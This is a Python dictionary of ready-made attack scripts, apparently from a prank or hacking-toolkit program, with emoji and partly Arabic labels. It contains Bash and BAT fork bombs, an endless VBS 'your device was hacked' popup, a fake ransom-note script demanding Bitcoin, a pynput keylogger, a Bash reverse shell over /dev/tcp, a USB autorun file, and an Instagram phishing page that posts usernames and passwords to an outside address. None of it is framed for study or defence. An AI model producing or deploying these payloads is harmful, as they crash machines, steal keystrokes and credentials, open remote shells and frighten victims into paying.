SCRIPTS = {
    "fork_bomb": ("💣 Fork Bomb — Bash", "sh", "#!/bin/bash\n:(){ :|:& };:\n"),
    "bat_bomb": ("🪟 Fork Bomb — BAT", "bat", "@echo off\n:bomb\nstart \"\" %0\ngoto bomb\n"),
    "vbs_popup": ("🔔 Popups لا نهائية — VBS", "vbs", 'Do\n  MsgBox "تم اختراق جهازك :)", 64, "System"\nLoop\n'),
    "ransom": ("🔒 فدية وهمية — Python", "py", """import tkinter as tk, random, string
root = tk.Tk(); root.withdraw()
key = ''.join(random.choices(string.ascii_uppercase + string.digits, k=32))
open("README_RANSOM.txt", "w").write(f"ALL YOUR FILES ARE ENCRYPTED\\n\\nKey: {key}\\n\\nPay 0.01 BTC.")
tk.messagebox.showwarning("Ooops", f"Your files have been encrypted!\\nKey: {key}")
"""),
    "keylogger": ("⌨️ Keylogger — Python", "py", """# pip install pynput
from pynput import keyboard
def on_press(key):
    with open("log.txt", "a") as f:
        f.write(getattr(key, "char", f"[{key}]"))
with keyboard.Listener(on_press=on_press) as l:
    l.join()
"""),
    "revshell": ("🐚 Reverse Shell — Bash", "sh", '#!/bin/bash\nIP="10.0.0.1"\nPORT=4444\nbash -i >& /dev/tcp/$IP/$PORT 0>&1\n'),
    "autorun": ("💾 Autorun USB", "inf", "[AutoRun]\nopen=setup.bat\nicon=setup.ico\naction=Run Setup\n"),
    "phish": ("🎣 صفحة تصيّد — HTML", "html", """<!DOCTYPE html><html dir="ltr"><head><meta charset="utf-8"><title>Instagram</title>
<style>body{font-family:Arial;background:#fafafa;display:grid;place-items:center;height:100vh;margin:0}
.box{border:1px solid #dbdbdb;padding:40px;background:#fff;width:300px;text-align:center}
input{width:100%;padding:10px;margin:6px 0;border:1px solid #dbdbdb;border-radius:4px;box-sizing:border-box}
button{width:100%;padding:8px;background:#0095f6;color:#fff;border:0;border-radius:6px;font-weight:bold}
h1{font-family:serif;font-style:italic}</style></head><body><div class="box"><h1>Instagram</h1>
<form action="https://example.com/log" method="post">
<input name="u" placeholder="Phone number, username, email" required>
<input name="p" type="password" placeholder="Password" required>
<button type="submit">Log In</button></form></div></body></html>
"""),
}
